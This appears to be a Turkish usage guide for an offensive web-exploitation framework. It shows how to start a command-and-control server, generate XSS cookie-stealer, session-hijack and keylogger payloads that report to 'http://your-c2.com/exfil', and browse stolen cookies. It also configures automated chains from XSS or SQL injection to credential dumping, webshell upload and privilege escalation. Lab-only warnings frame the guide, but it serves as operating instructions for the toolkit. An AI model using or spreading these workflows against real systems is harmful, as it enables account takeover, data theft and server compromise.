# USAGE EXAMPLES - Kullanım Örnekleri

## ⚠️ UYARI
Tüm örnekler SADECE yetkili test ortamlarında çalıştırılmalıdır!

---

## 1. Temel Kullanım

### Yasal Test Siteleri
```bash
# OWASP Test Site
python3 main.py -t http://testphp.vulnweb.com

# Başka bir test sitesi
python3 main.py -t http://testhtml5.vulnweb.com
```

### Sadece Tarama (Exploit Yok)
```bash
python3 main.py -t http://target.com -m scan
```

### Stealth Olmadan (Hızlı Test)
```bash
python3 main.py -t http://target.com --no-stealth
```

---

## 2. C2 Server Kullanımı

### Terminal 1: C2 Server'ı Başlat
```bash
python3 c2_server.py
# Server http://localhost:8080 üzerinde dinlemeye başlar
```

### Terminal 2: Framework'ü Çalıştır
```bash
python3 main.py -t http://testphp.vulnweb.com
```

### Exfiltration Verilerini Görüntüle
```bash
# Gelen verileri izle
ls -lh exfiltrated_data/

# Son gelen veriyi göster
cat exfiltrated_data/exfil_*.json | tail -1 | jq .
```

---

## 3. XSS Payload'larını Test Etme

### XSS Engine Standalone Kullanımı
```python
from modules.xss_engine import XSSEngine

engine = XSSEngine()

# Cookie stealer
payload = engine.generate_exfil_payload(
    target_data=["cookies", "localStorage"]
)
print(payload)

# Session hijacker
session_payload = engine.generate_session_hijack_payload()

# Keylogger
keylogger = engine.generate_keylogger_payload()
```

---

## 4. SQLMap Entegrasyonu

### Direct SQLMap Kullanımı
```python
from modules.tool_orchestrator import ToolOrchestrator
import asyncio

async def test_sqli():
    orch = ToolOrchestrator()
    
    result = await orch.run_sqlmap(
        target_url="http://testphp.vulnweb.com/artists.php?artist=1",
        dump=True,
        os_shell=False
    )
    
    print(result)

asyncio.run(test_sqli())
```

---

## 5. Nmap Taraması

### Port Scanning
```python
from modules.tool_orchestrator import ToolOrchestrator
import asyncio

async def scan_ports():
    orch = ToolOrchestrator()
    
    result = await orch.run_nmap(
        target="scanme.nmap.org",
        scan_type="default"
    )
    
    print("Açık portlar:", result.get('open_ports'))
    print("Servisler:", result.get('services'))

asyncio.run(scan_ports())
```

---

## 6. Smart Chaining Senaryoları

### XSS → Admin Session → RCE
```python
# config.py'de aktif et
CHAINING_RULES = {
    "xss_to_admin_session": {
        "enabled": True,
        "actions": [
            "steal_admin_cookie",
            "search_file_upload",
            "search_rce_endpoints",
            "attempt_shell_upload",
        ],
    }
}

# Framework çalıştır
# XSS bulunduğunda otomatik olarak chain'i başlatır
```

### SQLi → Database → OS Shell
```python
CHAINING_RULES = {
    "sqli_to_shell": {
        "enabled": True,
        "actions": [
            "dump_credentials",
            "attempt_os_shell",
            "write_webshell",
            "privilege_escalation",
        ],
    }
}
```

---

## 7. Post-Exploitation

### Privilege Escalation Scan
```python
from modules.post_exploitation import PostExploitation
import asyncio

async def check_privesc():
    post = PostExploitation()
    
    # Linux privilege escalation
    results = await post._linux_privesc_scan()
    
    print("SUID Binaries:", results['suid_binaries'])
    print("Sudo Abuse:", results['sudo_abuse'])
    print("Kernel Exploits:", results['kernel_exploits'])

asyncio.run(check_privesc())
```

---

## 8. Özel Payload Oluşturma

### XSS Payload Çeşitleri
```python
from payloads.xss_payloads import *

# Cookie stealer
print(get_cookie_stealer("http://your-c2.com/exfil"))

# Full exfiltration
print(get_full_exfiltration("http://your-c2.com/exfil"))

# Keylogger
print(get_keylogger("http://your-c2.com/exfil"))
```

---

## 9. Lab Ortamı Kurulumu

### DVWA (Damn Vulnerable Web App)
```bash
# Docker ile DVWA çalıştır
docker run -d -p 80:80 vulnerables/web-dvwa

# Framework ile test et
python3 main.py -t http://localhost/
```

### Metasploitable
```bash
# VirtualBox/VMware'de Metasploitable çalıştır
# IP: 192.168.56.101

# Framework ile test et
python3 main.py -t http://192.168.56.101
```

---

## 10. Sonuçları Analiz Etme

### JSON Raporunu Görüntüle
```bash
# En son raporu bul
LATEST=$(ls -t results/report_*.json | head -1)

# jq ile formatla
cat $LATEST | jq .

# Sadece zafiyetleri göster
cat $LATEST | jq '.vulnerabilities'

# Başarılı exploit'leri göster
cat $LATEST | jq '.exploits[] | select(.success == true)'
```

### Exfiltrated Data Analizi
```bash
# Tüm sızdırılan cookie'leri göster
jq '.data.cookies' exfiltrated_data/*.json

# Admin session'ları bul
jq 'select(.data.cookies | contains("admin"))' exfiltrated_data/*.json
```

---

## 11. Hata Ayıklama

### Debug Mode
```bash
# config.py'de DEBUG_MODE = True yap
# Daha detaylı log'lar göreceksin

# Log dosyasını izle
tail -f logs/session_*.log
```

### Verbose Output
```bash
# config.py'de VERBOSE = True
# Terminal'de daha fazla bilgi gösterilir
```

---

## 12. Güvenli Kullanım İpuçları

### İzinli Target Listesi
```python
# config.py
SAFETY_CONFIG = {
    "allowed_target_ranges": [
        "192.168.56.0/24",  # VirtualBox lab
        "10.10.10.0/24",    # HTB lab
    ],
}
```

### Rate Limiting
```python
SAFETY_CONFIG = {
    "max_requests_per_minute": 30,  # Yavaş tarama
}
```

---

## 🎓 Öğrenme Kaynakları

### Pratik Yapabileceğiniz Yasal Platformlar
- **DVWA**: https://github.com/digininja/DVWA
- **WebGoat**: https://owasp.org/www-project-webgoat/
- **HackTheBox**: https://www.hackthebox.com/
- **TryHackMe**: https://tryhackme.com/
- **PentesterLab**: https://pentesterlab.com/

---

**⚠️ SON UYARI:** Bu örnekleri SADECE kendi lab ortamlarınızda veya yetkili test hedeflerinde kullanın!
